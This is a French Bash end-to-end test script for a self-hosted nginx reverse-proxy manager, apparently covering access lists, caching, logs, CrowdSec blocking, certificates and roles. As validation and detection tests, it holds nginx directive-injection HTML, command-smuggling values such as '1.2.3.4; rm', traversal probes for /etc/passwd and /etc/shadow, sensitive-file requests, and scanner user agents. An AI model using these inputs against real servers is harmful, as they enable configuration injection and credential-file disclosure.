check "satisfaire au moins une : IP refusée mais identifiants valides → 200" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R -u marie:MotDePasse-123 http://open.test.lan/) == 200 ]]'
check "transmission de l'authentification au service" '[[ $(curl -s $R -u marie:MotDePasse-123 http://open.test.lan/) == *authorization* ]]'
api PUT /api/access-lists/$ALID '{"name":"Test","items":[],"clients":[{"directive":"deny","address":"127.0.0.1"}],"deniedAction":"403"}' > /dev/null
check "refus d'IP → 403 par défaut" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/) == 403 ]]'
api PUT /api/access-lists/$ALID '{"name":"Test","items":[],"clients":[{"directive":"deny","address":"127.0.0.1"}],"deniedAction":"default"}' > /dev/null
check "refus d'IP → site par défaut (page Félicitations)" '[[ $(curl -s $R http://open.test.lan/) == *"Félicitations"* ]]'
api PUT /api/settings/general '{"defaultSite":"redirect","defaultRedirect":"https://example.org/"}' > /dev/null
check "refus d'IP → redirection du site par défaut" '[[ $(curl -s -o /dev/null -w "%{redirect_url}" $R http://open.test.lan/x) == https://example.org/ ]]'
echo "== Site par défaut : page personnalisée"
cat > /tmp/e2e/page.html <<'HTML'
<!doctype html><html><body><h1>Maison d'Éric</h1><p>prix $5 et \ antislash</p><script>const a = `${x}`;</script>
<!-- '; } server { listen 9999; return 200 'pirate -->
</body></html>
HTML
CP=$(node -e "console.log(JSON.stringify({defaultSite:'custom',defaultHtmlStatus:404,defaultHtml:require('fs').readFileSync('/tmp/e2e/page.html','utf8')}))")
check "page personnalisée vide refusée" '[[ $(api PUT /api/settings/general "{\"defaultSite\":\"custom\",\"defaultHtml\":\"\",\"defaultHtmlStatus\":200}") == *"Collez le code HTML"* ]]'
check "code de réponse non prévu refusé" '[[ $(api PUT /api/settings/general "{\"defaultSite\":\"custom\",\"defaultHtml\":\"x\",\"defaultHtmlStatus\":302}") == *"Code de réponse invalide"* ]]'
api PUT /api/settings/general "$CP" > /dev/null
check "page personnalisée servie à l identique avec le code choisi ($, apostrophes, antislash, accents)" '[[ $(curl -s -o /tmp/e2e/got.html -w "%{http_code}" --resolve inconnu.test.lan:80:127.0.0.1 http://inconnu.test.lan/) == 404 ]] && cmp -s /tmp/e2e/page.html /tmp/e2e/got.html'
check "contenu piégé : aucune directive injectée dans nginx (port 9999 fermé)" '! curl -s -o /dev/null --max-time 2 http://127.0.0.1:9999/ && ! ss -ltn | grep -q ":9999 "'
check "refus d IP d une liste d accès → page personnalisée" '[[ $(curl -s -o /tmp/e2e/got2.html -w "%{http_code}" $R http://open.test.lan/) == 404 ]] && cmp -s /tmp/e2e/page.html /tmp/e2e/got2.html'
api PUT /api/settings/general '{"defaultSite":"custom","defaultHtmlStatus":444}' > /dev/null
check "page personnalisée en 444 : connexion fermée sans réponse" '[[ $(curl -s -o /dev/null -w "%{http_code}" --resolve inconnu.test.lan:80:127.0.0.1 http://inconnu.test.lan/) == 000 ]]'
api PUT /api/settings/general '{"defaultSite":"congratulations"}' > /dev/null
api PUT /api/access-lists/$ALID '{"name":"Test","satisfyAny":true,"passAuth":true,"items":[{"username":"marie","password":"MotDePasse-123"}],"clients":[{"directive":"deny","address":"127.0.0.1"}]}' > /dev/null
check "liste utilisée non supprimable" '[[ $(api DELETE /api/access-lists/$ALID) == *utilisée* ]]'
check "liste d accès : utilisateur avec « : » ou saut de ligne et règle IP piégée refusés" '{ [[ $(api POST /api/access-lists "{\"name\":\"x\",\"items\":[{\"username\":\"a:b\",\"password\":\"12345678\"}]}") == *invalide* ]]; } && { [[ $(api POST /api/access-lists "{\"name\":\"x\",\"items\":[{\"username\":\"a\\nroot\",\"password\":\"12345678\"}]}") == *invalide* ]]; } && { [[ $(api POST /api/access-lists "{\"name\":\"x\",\"clients\":[{\"directive\":\"allow\",\"address\":\"1.2.3.4; deny all\"}]}") == *invalide* ]]; }'
check "plage IPv6 acceptée" '[[ $(api POST /api/access-lists "{\"name\":\"v6\",\"clients\":[{\"directive\":\"allow\",\"address\":\"fd00::/8\"}]}") == *fd00* ]]'
check "fichier htpasswd non lisible par tous" '[[ $(stat -c %a $NG/access/$ALID.htpasswd) == 640 ]]'
api PUT /api/proxy-hosts/$OID "{\"domains\":\"open.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"accessListId\":$ALID,\"cachingEnabled\":true}" > /dev/null
check "cache + liste d'accès : ressource statique protégée (pas de contournement)" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R -H "X-Forwarded-For: 1.2.3.4" http://open.test.lan/app.css) == 401 ]]'
api PUT /api/proxy-hosts/$OID '{"domains":"open.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"cachingEnabled":true}' > /dev/null

echo "== Mise en cache des ressources"
curl -s -o /dev/null $R "http://open.test.lan/style.css?v=$$"
H2=$(curl -s -D - -o /dev/null $R "http://open.test.lan/style.css?v=$$")
check "2e requête servie depuis le cache (HIT, Cache-Control 30 min)" '{ [[ ${H2,,} == *"x-cache-status: hit"* ]]; } && { [[ ${H2,,} == *"cache-control: max-age=1800"* ]]; }'
check "pages dynamiques non mises en cache" '[[ $(curl -s -D - -o /dev/null $R http://open.test.lan/page) != *X-Cache-Status* ]]'
check "dossier de cache créé" '[[ -d /var/cache/nginx/rpm ]]'
api PUT /api/proxy-hosts/$OID '{"domains":"open.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' > /dev/null
check "cache désactivé : plus d'en-tête X-Cache-Status" '[[ $(curl -s -D - -o /dev/null $R "http://open.test.lan/style.css?v=x$$") != *X-Cache-Status* ]]'

echo "== Rechargement refusé par nginx détecté"
check "port de stream déjà utilisé : erreur, rien n est modifié, nginx sert toujours" '{ [[ $(api POST /api/streams "{\"incomingPort\":9000,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9100}") == *"refusé de recharger"* && $(api GET /api/streams) != *"\"incomingPort\":9000"* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" $R http://go.test.lan/) == 302 ]]; }'

echo "== Gravatar"
EXP=$(printf '%s' 'admin@example.com' | sha256sum | cut -d' ' -f1)
check "empreinte Gravatar (SHA-256 de l'e-mail) fournie" '[[ $(api GET /api/users) == *"$EXP"* ]]'
check "CSP autorise uniquement gravatar.com en plus" '[[ $(curl -s -D - -o /dev/null $ADMIN/) == *"img-src '"'"'self'"'"' data: https://gravatar.com https://www.gravatar.com;"* ]]'
api PUT /api/settings/general '{"gravatar":false}' > /dev/null
check "Gravatar désactivable" '[[ $(api GET /api/users) != *"$EXP"* ]]'
api PUT /api/settings/general '{"gravatar":true}' > /dev/null

echo "== Journaux"
curl -s -o /dev/null $R http://open.test.lan/trace-journal
sleep 0.3
check "journaux : journal par hôte listé et lisible" '{ [[ $(api GET /api/logs/sources) == *"proxy-host-${OID}_access"* ]]; } && { [[ $(api GET "/api/logs?source=proxy-host-${OID}_access&q=trace-journal") == *trace-journal* ]]; }'
# Jour précédent : archive compressée, comme après logrotate
HIER=$(date -d yesterday +%F); HN=$(LC_ALL=C date -d yesterday "+%d/%b/%Y")
echo "[$HN:10:00:00 +0000] 200 200 - GET http open.test.lan \"/trace-hier\" [Client 203.0.113.7] [Length 1] [Gzip -] [Sent-to 127.0.0.1] \"x\" \"-\"" | gzip > "$RPM_LOG_DIR/proxy-host-${OID}_access.log.2.gz"
touch -d yesterday "$RPM_LOG_DIR/proxy-host-${OID}_access.log.2.gz"
chmod 644 "$RPM_LOG_DIR/proxy-host-${OID}_access.log.2.gz"
check "journaux : jour précédent lu dans l archive, jour invalide refusé" '{ [[ $(api GET "/api/logs?source=proxy-host-${OID}_access&day=$HIER") == *trace-hier*"\"days\""* || $(api GET "/api/logs?source=proxy-host-${OID}_access&day=$HIER") == *"$HIER"*trace-hier* ]]; } && { [[ $(api GET "/api/logs?source=proxy-host-${OID}_access&day=$HIER") != *trace-journal* ]]; } && { [[ $(api GET "/api/logs?source=rpm&day=..%2Fx") == *"Jour invalide"* ]]; }'
rm -f "$RPM_LOG_DIR/proxy-host-${OID}_access.log.2.gz"
check "journal du service RPM (sans mot de passe initial)" '{ [[ $(api GET "/api/logs?source=rpm") == *"configuration nginx"* ]]; } && { [[ $(api GET "/api/logs?source=rpm&lines=5000") != *"$PW"* ]]; }'
check "journaux : traversée refusée, réservés aux administrateurs" '{ [[ $(api GET "/api/logs?source=../../../etc/passwd") == *introuvable* && $(api GET "/api/logs?source=%2Fetc%2Fshadow") == *introuvable* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" "$ADMIN/api/logs?source=rpm") == 401 ]]; }'

echo "== Statistiques du tableau de bord"
st() { api GET "/api/dashboard/stats?range=$1&fresh=1" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const j=JSON.parse(s);console.log(eval(process.argv[1]))})" "$2"; }
check "statistiques protégées sans session" '[[ $(curl -s -o /dev/null -w "%{http_code}" $ADMIN/api/dashboard/stats) == 401 ]]'
check "périodes : 24 h, 7 jours, 30 jours, inconnue → 24 h" '{ [[ $(st 24h "j.series.length+j.unit") == 24hour ]]; } && { [[ $(st 7d "j.series.length+j.unit") == 7day ]]; } && { [[ $(st 30d "j.series.length") == 30 ]]; } && { [[ $(st nimporte "j.range") == 24h ]]; }'
N1=$(st 24h "j.totals.requests")
for i in 1 2 3; do curl -s -o /dev/null $R http://open.test.lan/stats-$i; done; sleep 1.2
check "requêtes nginx comptées, hôte classé, total = somme des tranches" '{ [[ $(st 24h "j.totals.requests") == $((N1+3)) ]]; } && { [[ $(st 24h "j.hosts.map(h=>h.label).join()") == *open.test.lan* ]]; } && { [[ $(st 24h "j.series.reduce((a,b)=>a+b.s2+b.s3+b.s4+b.s5,0)===j.totals.requests") == true ]]; }'
U1=$(st 24h "j.totals.upstreamErrors")
T=$(LC_ALL=C date -d '-2 hours' '+%d/%b/%Y:%H:%M:%S %z')
OLD=$(LC_ALL=C date -d '-40 days' '+%d/%b/%Y:%H:%M:%S %z')
printf '[%s] 502 502 - GET https gz.test.lan "/a" [Client 198.51.100.7] [Length 10] [Gzip -] [Sent-to 127.0.0.1:1] "-" "-"\n[%s] 504 504 - GET https gz.test.lan "/b" [Client 198.51.100.7] [Length 10] [Gzip -] [Sent-to 127.0.0.1:1] "-" "-"\nligne illisible\n[%s] 200 200 - GET https gz.test.lan "/vieux" [Client 198.51.100.7] [Length 10] [Gzip -] [Sent-to 127.0.0.1:1] "-" "-"\n' "$T" "$T" "$OLD" | gzip > $RPM_LOG_DIR/proxy-host-9999_access.log.3.gz
check "journal archivé .gz lu, ligne illisible et entrée trop ancienne ignorées (+2)" '[[ $(st 24h "j.totals.requests") == $((N1+5)) ]]'
check "erreurs amont 502/504 comptées" '[[ $(st 24h "j.totals.upstreamErrors") == $((U1+2)) ]]'
check "hôte supprimé signalé comme tel" '[[ $(st 24h "j.hosts.map(h=>h.label).join()") == *"#9999 (supprimé)"* ]]'
check "client le plus actif compté par IP" '[[ $(st 24h "j.clients.some(c=>c.ip===\"198.51.100.7\"&&c.count===2)") == true ]]'
stf() { api GET "/api/dashboard/stats?range=24h&filters=$(node -e 'console.log(encodeURIComponent(process.argv[1]))' "$1")" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const j=JSON.parse(s);console.log(eval(process.argv[1]))})" "$2"; }
check "filtre IP : ses requêtes et ses hôtes uniquement" '{ [[ $(stf "[{\"field\":\"ip\",\"op\":\"eq\",\"value\":\"198.51.100.7\"}]" "j.totals.requests") == 2 ]]; } && { [[ $(stf "[{\"field\":\"ip\",\"op\":\"eq\",\"value\":\"198.51.100.7\"}]" "j.hosts.map(h=>h.key).join()") == proxy-host-9999 ]]; }'
check "filtre hôte : IP et codes de cet hôte uniquement" '[[ $(stf "[{\"field\":\"host\",\"op\":\"eq\",\"value\":\"proxy-host-9999\"}]" "j.clients.map(c=>c.ip).join()+\"|\"+j.statuses.map(x=>x.code).sort().join()") == "198.51.100.7|502,504" ]]'
check "exclusion : total diminué de 2" '[[ $(stf "[{\"field\":\"host\",\"op\":\"ne\",\"value\":\"proxy-host-9999\"}]" "j.totals.requests") == $((N1+3)) ]]'
check "filtres classe 5xx, code exact 504 et chemin" '{ [[ $(stf "[{\"field\":\"status\",\"op\":\"eq\",\"value\":\"5xx\"},{\"field\":\"status\",\"op\":\"eq\",\"value\":\"504\"}]" "j.statuses.length>0") == true && $(stf "[{\"field\":\"status\",\"op\":\"eq\",\"value\":\"504\"},{\"field\":\"ip\",\"op\":\"eq\",\"value\":\"198.51.100.7\"}]" "j.totals.requests") == 1 ]]; } && { [[ $(stf "[{\"field\":\"path\",\"op\":\"eq\",\"value\":\"/a\"}]" "j.totals.requests") == 1 ]]; }'
check "pays : adresses locales classées « LAN »" '[[ $(stf "[]" "j.countries.some(c=>c.cc===\"LAN\")") == true && $(stf "[{\"field\":\"country\",\"op\":\"eq\",\"value\":\"LAN\"}]" "j.clients.every(c=>c.country===\"LAN\")") == true ]]'
check "filtres invalides ignorés sans erreur" '[[ $(stf "[{\"field\":\"rm -rf\",\"value\":\"x\"},{\"field\":\"status\",\"value\":\"999\"}]" "j.filters.length") == 0 && $(api GET "/api/dashboard/stats?filters=pas%20du%20json" | grep -c totals) == 1 ]]'
OPID=$(api GET /api/proxy-hosts | node -pe "JSON.parse(require('fs').readFileSync(0)).find(h=>h.domains[0]==='open.test.lan').id")
check "libellé du filtre hôte = domaine" '[[ $(stf "[{\"field\":\"host\",\"op\":\"eq\",\"value\":\"proxy-host-$OPID\"}]" "j.filters[0].label") == open.test.lan ]]'
check "géolocalisation hors ligne (8.8.8.8 → US, 2a01:cb00:: → FR)" '[[ $(node --input-type=module -e "import { countryOf } from \"./src/geoip.js\"; console.log(countryOf(\"8.8.8.8\") + countryOf(\"2a01:cb00::1\") + countryOf(\"10.1.2.3\"))") == USFRLAN ]]'
check "carte du monde servie" '[[ $(curl -s $ADMIN/world.json | head -c 200) == *shapes* ]]'
rm -f $RPM_LOG_DIR/proxy-host-9999_access.log.3.gz
check "résultat mis en cache sans fresh=1" '[[ $(api GET "/api/dashboard/stats?range=24h" | grep -c 9999) == 1 ]]'

echo "== CrowdSec : détection et blocage"
# Client extérieur simulé : adresse publique fixe (États-Unis), ajoutée à lo le temps du test. L adresse de la machine
# pourrait être privée (jamais bloquée) ou située dans un pays bloqué plus loin (France, Belgique).
if [[ -z ${EXT:-} ]]; then
  EXT=12.34.56.2
  ip addr add $EXT/32 dev lo 2>/dev/null && { RESTORE="ip addr del $EXT/32 dev lo 2>/dev/null; ${RESTORE:-true}"; trap "$RESTORE" EXIT; }
fi
RX="--resolve open.test.lan:80:$EXT"
cs() { api GET /api/crowdsec | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const j=JSON.parse(s);console.log(eval(process.argv[1]))})" "$1"; }
waitcode() { for i in $(seq 1 30); do [[ $(curl -s -o /dev/null -w '%{http_code}' $RX http://open.test.lan/ok) == "$1" ]] && return 0; sleep 0.5; done; return 1; }
check "CrowdSec actif par défaut, 8 scénarios" '[[ $(cs "j.settings.enabled+\" \"+j.settings.mode+\" \"+j.scenarios.length") == "true ban 8" ]]'
check "client extérieur servi normalement ($EXT)" '[[ $(curl -s -o /dev/null -w "%{http_code}" $RX http://open.test.lan/ok) == 200 ]]'
curl -s -o /dev/null $RX http://open.test.lan/.env; curl -s -o /dev/null $RX http://open.test.lan/.git/config
check "2 fichiers sensibles demandés → client bloqué (403)" 'waitcode 403'
check "décision enregistrée avec la raison, autres clients non touchés" '{ [[ $(cs "j.decisions.filter(d=>d.ip===\"$EXT\").map(d=>d.scenario+\"|\"+d.reason+\"|\"+/\\.env/.test(d.detail)).join()") == "sensitive-files|Fichiers sensibles|true" ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/ok) == 200 ]]; }'
check "nginx : adresse dans la liste de blocage (HTTP et streams)" 'grep -q "$EXT 1;" $NG/crowdsec/bans.conf && grep -q "deny $EXT;" $NG/crowdsec/stream-deny.conf && grep -q "crowdsec/stream-deny.conf" $NG/stream/*.conf'
check "panel refusé au client bloqué" '[[ $(curl -s -o /dev/null -w "%{http_code}" http://$EXT:8081/api/auth/status) == 403 ]]'
for i in 1 2 3; do curl -s -o /dev/null $RX http://open.test.lan/encore-$i; done; attends '[[ $(cs "j.decisions.find(d=>d.ip===\"$EXT\")?.blocked") -ge 3 ]]'
check "requêtes refusées comptées, pays des clients bloqués calculé" '{ [[ $(cs "j.decisions.find(d=>d.ip===\"$EXT\").blocked") -ge 3 ]]; } && { [[ $(cs "j.stats.countries.length>0 && j.stats.active>=1") == true ]]; }'
DID=$(cs "j.decisions.find(d=>d.ip===\"$EXT\").id")
api DELETE /api/crowdsec/decisions/$DID >/dev/null
check "débloqué : de nouveau servi, historique « débloqué », pas en liste blanche" '{ waitcode 200; } && { [[ $(cs "j.settings.whitelist.length+\"|\"+j.alerts.find(a=>a.id==$DID).status") == "0|removed" ]]; }'
check "une seule requête suspecte ensuite : pas re-bloqué" 'curl -s -o /dev/null $RX http://open.test.lan/.env; sleep 2.5; [[ $(curl -s -o /dev/null -w "%{http_code}" $RX http://open.test.lan/ok) == 200 ]]'
curl -s -o /dev/null $RX http://open.test.lan/wp-config.php
check "récidive → bloqué à nouveau" 'waitcode 403'
api DELETE /api/crowdsec/decisions/$(cs "j.decisions.find(d=>d.ip===\"$EXT\").id") >/dev/null; waitcode 200
curl -s -o /dev/null $R -A "Mozilla/5.0 (compatible; nikto/2.5)" http://open.test.lan/ ; sleep 2.5
check "réseau local jamais bloqué (même avec un outil d attaque)" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/ok) == 200 && $(cs "j.decisions.some(d=>d.ip===\"127.0.0.1\")") == false ]]'
curl -s -o /dev/null $RX -A "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)" http://open.test.lan/introuvable-1
check "robot d indexation annoncé : navigation normale acceptée" '[[ $(curl -s -o /dev/null -w "%{http_code}" $RX http://open.test.lan/ok) == 200 ]]'
check "blocage manuel d une plage et indéfini (-1 seulement)" '{ [[ $(api POST /api/crowdsec/decisions "{\"ip\":\"203.0.113.0/24\",\"minutes\":60,\"reason\":\"test\"}") == *"Blocage manuel"* ]] && attends "grep -q \"203.0.113.0/24 1;\" $NG/crowdsec/bans.conf"; } && { [[ $(api POST /api/crowdsec/decisions "{\"ip\":\"198.51.100.77\",\"minutes\":-1,\"reason\":\"test\"}") == *"Blocage manuel"* ]] && [[ $(api GET /api/crowdsec) == *"\"ip\":\"198.51.100.77\""*"9999-12-31"* ]] && attends "grep -q \"198.51.100.77 1;\" $NG/crowdsec/bans.conf"; } && { [[ $(api POST /api/crowdsec/decisions "{\"ip\":\"198.51.100.78\",\"minutes\":-5}") == *"Durée invalide"* ]]; }'
check "blocage manuel : sa propre adresse, adresse ou liste blanche invalide refusées" '{ [[ $(api POST /api/crowdsec/decisions "{\"ip\":\"127.0.0.1\"}") == *"propre adresse"* ]]; } && { [[ $(api POST /api/crowdsec/decisions "{\"ip\":\"1.2.3.4; rm\"}") == *invalide* ]]; } && { [[ $(api PUT /api/crowdsec/settings "{\"whitelist\":\"pas-une-ip\"}") == *invalide* ]]; }'
api PUT /api/crowdsec/settings '{"mode":"simulation"}' >/dev/null
curl -s -o /dev/null $RX -A "sqlmap/1.8" http://open.test.lan/ ; sleep 2.5
check "mode simulation : détection enregistrée sans blocage" '[[ $(curl -s -o /dev/null -w "%{http_code}" $RX http://open.test.lan/ok) == 200 && $(cs "j.alerts[0].status+\"|\"+j.alerts[0].scenario") == "simulation|scanner-ua" ]]'
api PUT /api/crowdsec/settings '{"mode":"ban"}' >/dev/null
api DELETE /api/crowdsec/decisions/$(cs "j.decisions.find(d=>d.ip===\"203.0.113.0/24\").id") >/dev/null

echo "== Certificats : type de clé"
check "type de clé réel lu sur le certificat importé (RSA 2048)" '[[ $(api GET /api/certificates | grep -o "\"key\":\"[^\"]*\"" | head -1) == "\"key\":\"RSA 2048\"" ]]'
api PUT /api/settings/general '{"letsencryptEmail":"admin@example.com"}' >/dev/null
LEC=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["le.test.lan"],"keyType":"rsa-3072"}' | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{const j=JSON.parse(s);console.log(j.id+' '+j.keyType)})")
check "Let s Encrypt : RSA 3072, ancienne valeur « rsa » → 4096, passage en ECDSA P-384" '{ [[ ${LEC#* } == rsa-3072 ]]; } && { [[ $(api POST /api/certificates "{\"provider\":\"letsencrypt\",\"domains\":[\"le2.test.lan\"],\"keyType\":\"rsa\"}") == *"\"keyType\":\"rsa-4096\""* ]]; } && { [[ $(api POST /api/certificates/${LEC% *}/key-type "{\"keyType\":\"ecdsa-384\"}") == *"\"keyType\":\"ecdsa-384\""* ]]; }'
check "type de clé inconnu ou sur certificat importé refusé" '{ [[ $(api POST /api/certificates/${LEC% *}/key-type "{\"keyType\":\"dsa-1024\"}") == *inconnu* ]]; } && { [[ $(api POST /api/certificates/$CID/key-type "{\"keyType\":\"rsa-2048\"}") == *"Let'"'"'s Encrypt"* ]]; }'

echo "== Let's Encrypt (certbot simulé : tout le parcours, y compris par l assistant root)"
lec() { api GET /api/certificates | node -pe "const j=JSON.parse(require('fs').readFileSync(0)).find(c=>c.id==$1); j ? String(j.$2) : 'absent'"; }
waitcert() { local s; for i in $(seq 1 50); do s=$(lec $1 status); [[ $s != pending ]] && break; sleep 0.3; done; echo $s; }
idof() { node -pe "JSON.parse(require('fs').readFileSync(0)).id"; }
check "certificats demandés plus haut (RSA 3072/4096, ECDSA P-384) : obtenus" '[[ $(waitcert ${LEC% *}) == valid ]] && [[ $(lec ${LEC% *} onDisk.key) == "ECDSA P-384" ]]'
LE1=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["le-web.test.lan","www.le-web.test.lan"],"keyType":"ecdsa-256"}' | idof)
check "HTTP-01 (webroot) : obtenu, expiration et type de clé lus" '[[ $(waitcert $LE1) == valid ]] && [[ $(lec $LE1 expiresAt) == 20* ]] && [[ $(lec $LE1 onDisk.key) == "ECDSA P-256" ]] && grep -q "\"webroot\":\"$ACME\"" $FAKE_CERTBOT_LOG'
LE2=$(api POST /api/certificates '{"provider":"letsencrypt","domains":"*.wild.test.lan wild.test.lan","dnsChallenge":true,"dnsProvider":"cloudflare","dnsCredentials":"dns_cloudflare_api_token = abc123","propagationSeconds":30,"keyType":"ecdsa-384"}' | idof)
check "DNS-01 Cloudflare, joker, propagation : obtenu, identifiants transmis à certbot" '[[ $(waitcert $LE2) == valid ]] && grep -q "dns_cloudflare_api_token = \*\*\*" $FAKE_CERTBOT_LOG'
NREQ=$(wc -l < $FAKE_CERTBOT_LOG)
api POST /api/certificates/$LE2/renew >/dev/null
check "renouvellement forcé : nouveau certificat" '[[ $(waitcert $LE2) == valid ]] && [[ $(wc -l < $FAKE_CERTBOT_LOG) -gt $NREQ ]] && tail -1 $FAKE_CERTBOT_LOG | grep -q "force-renewal"'
api POST /api/proxy-hosts "{\"domains\":\"a.wild.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"certificateId\":$LE2,\"forceSsl\":true}" >/dev/null
check "hôte HTTPS avec le certificat Let s Encrypt (joker) servi par nginx" '[[ $(curl -sk -o /dev/null -w "%{http_code}" --resolve a.wild.test.lan:443:127.0.0.1 https://a.wild.test.lan/) == 200 ]] && [[ $(echo | openssl s_client -connect 127.0.0.1:443 -servername a.wild.test.lan 2>/dev/null | openssl x509 -noout -subject) == *wild.test.lan* ]]'
LD=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["defaut.test.lan"]}' | idof)
check "type de clé par défaut : ECDSA P-384 (recommandation actuelle)" '[[ $(waitcert $LD) == valid && $(lec $LD onDisk.key) == "ECDSA P-384" && $(lec $LD weakKey) == false ]]'
check "clé P-256 signalée « déconseillée »" '[[ $(lec $LE1 weakKey) == true ]]'
P1=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["p1.test.lan"],"keyType":"rsa-2048"}' | idof); P2=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["p2.test.lan"],"keyType":"ecdsa-256"}' | idof); P3=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["p3.test.lan"]}' | idof)
check "3 demandes simultanées : traitées une par une, toutes obtenues (verrou certbot)" '[[ $(waitcert $P1) == valid && $(waitcert $P2) == valid && $(waitcert $P3) == valid ]] && ! grep -q "Another instance" <<<"$(api GET /api/certificates/$P2/log)$(api GET /api/certificates/$P3/log)"'
check "« Passer en P-384 » : toutes les clés déconseillées réémises" '[[ $(api POST /api/certificates/upgrade-keys) == *"\"upgraded\":3"* ]] && sleep 0.5 && [[ $(waitcert $LE1) == valid && $(waitcert $P1) == valid && $(waitcert $P2) == valid ]] && [[ $(lec $LE1 onDisk.key)/$(lec $P1 onDisk.key)/$(lec $P2 onDisk.key) == "ECDSA P-384/ECDSA P-384/ECDSA P-384" ]] && [[ $(api GET /api/certificates | node -pe "JSON.parse(require(\"fs\").readFileSync(0)).filter(c=>c.provider===\"letsencrypt\"&&c.weakKey).length") == 0 ]]'
for c in $LD $P1 $P2 $P3; do api DELETE /api/certificates/$c >/dev/null; done
check "demandes refusées avant certbot : joker sans DNS, nom sans point, délai invalide" '{ [[ $(api POST /api/certificates "{\"provider\":\"letsencrypt\",\"domains\":[\"*.x.test.lan\"]}") == *"challenge DNS"* ]]; } && { [[ $(api POST /api/certificates "{\"provider\":\"letsencrypt\",\"domains\":[\"intranet\"]}") == *"complets"* ]]; } && { [[ $(api POST /api/certificates "{\"provider\":\"letsencrypt\",\"domains\":[\"p.test.lan\"],\"dnsChallenge\":true,\"dnsProvider\":\"ovh\",\"propagationSeconds\":30.5}") == *"propagation"* ]]; }'
api PUT /api/settings/general '{"letsencryptEmail":"o'"'"'brien+rpm@exemple.be"}' >/dev/null
LE3=$(api POST /api/certificates '{"provider":"letsencrypt","domains":["xn--bcher-kva.test.lan"]}' | idof)
check "e-mail avec apostrophe et +, nom IDN (xn--) : acceptés" '[[ $(waitcert $LE3) == valid ]]'
api PUT /api/settings/general '{"letsencryptEmail":"admin@example.com"}' >/dev/null
api DELETE /api/certificates/$LE3 >/dev/null; sleep 1
check "suppression : certbot delete, fichiers retirés" '[[ $(lec $LE3 status) == absent ]] && tail -1 $FAKE_CERTBOT_LOG | grep -q "\"cmd\":\"delete\"" && [[ ! -e $LE/live/rpm-$LE3 ]]'
check "aucune demande certbot refusée par le contrôle" 'RF=0; for c in $(api GET /api/certificates | node -pe "JSON.parse(require(\"fs\").readFileSync(0)).filter(c=>c.provider===\"letsencrypt\").map(c=>c.id).join(\" \")"); do [[ $(api GET /api/certificates/$c/log) != *"refusée"* ]] || RF=1; done; [[ $RF == 0 ]]'

echo "== Rôles utilisateurs"
check "comptes existants : administrateurs" '[[ $(api GET /api/auth/status | grep -o "\"role\":\"[a-z]*\"" | head -1) == "\"role\":\"admin\"" ]]'
api POST /api/users '{"email":"lecteur@example.com","name":"Lecteur","password":"motdepasse-lecteur","role":"viewer"}' >/dev/null
api POST /api/users '{"email":"gestion@example.com","name":"Gestion","password":"motdepasse-gestion","role":"manager"}' >/dev/null
JV=/tmp/e2e/viewer.jar; JM=/tmp/e2e/manager.jar
curl -s -c $JV -H "content-type: application/json" -d '{"email":"lecteur@example.com","password":"motdepasse-lecteur"}' $ADMIN/api/auth/login >/dev/null
curl -s -c $JM -H "content-type: application/json" -d '{"email":"gestion@example.com","password":"motdepasse-gestion"}' $ADMIN/api/auth/login >/dev/null
as() { local jar=$1 m=$2 u=$3 d=${4:-}; if [[ -n $d ]]; then curl -s -o /dev/null -w "%{http_code}" -b $jar -H "content-type: application/json" -X $m "$ADMIN$u" -d "$d"; else curl -s -o /dev/null -w "%{http_code}" -b $jar -X $m "$ADMIN$u"; fi; }
check "lecture seule : consulte tout, ne modifie que son profil" '{ [[ $(as $JV GET /api/proxy-hosts) == 200 && $(as $JV GET /api/dashboard/stats) == 200 && $(as $JV GET /api/crowdsec) == 200 ]]; } && { [[ $(as $JV POST /api/proxy-hosts "{\"domains\":\"ro.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}") == 403 && $(as $JV POST /api/crowdsec/decisions "{\"ip\":\"203.0.113.9\"}") == 403 ]]; } && { [[ $(as $JV GET /api/users) == 403 && $(as $JV GET /api/settings) == 403 ]]; } && { [[ $(as $JV PUT /api/me "{\"name\":\"Lecteur 2\"}") == 200 && $(as $JV POST /api/me/2fa/setup) == 200 ]]; }'
check "gestionnaire : hôtes et blocages, pas de comptes ni de paramètres" '{ [[ $(as $JM POST /api/proxy-hosts "{\"domains\":\"gest.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}") == 200 ]]; } && { [[ $(as $JM POST /api/crowdsec/decisions "{\"ip\":\"203.0.113.99\",\"minutes\":5}") == 200 ]]; } && { [[ $(as $JM POST /api/users "{\"email\":\"x@example.com\"}") == 403 && $(as $JM PUT /api/settings/general "{}") == 403 && $(as $JM PUT /api/crowdsec/settings "{}") == 403 ]]; }'
check "rôles : on ne retire pas son propre rôle admin, rôle inconnu refusé" '{ [[ $(api PUT /api/users/1 "{\"role\":\"viewer\"}") == *"propre r"* ]]; } && { [[ $(api POST /api/users "{\"email\":\"r@example.com\",\"role\":\"root\"}") == *"\"role\":\"admin\""* || $(api PUT /api/users/1 "{\"role\":\"root\"}") == *inconnu* ]]; }'
# Chemins encodés : le routeur décode %XX (/%61pi = /api) ; ils ne doivent contourner ni la session ni les rôles
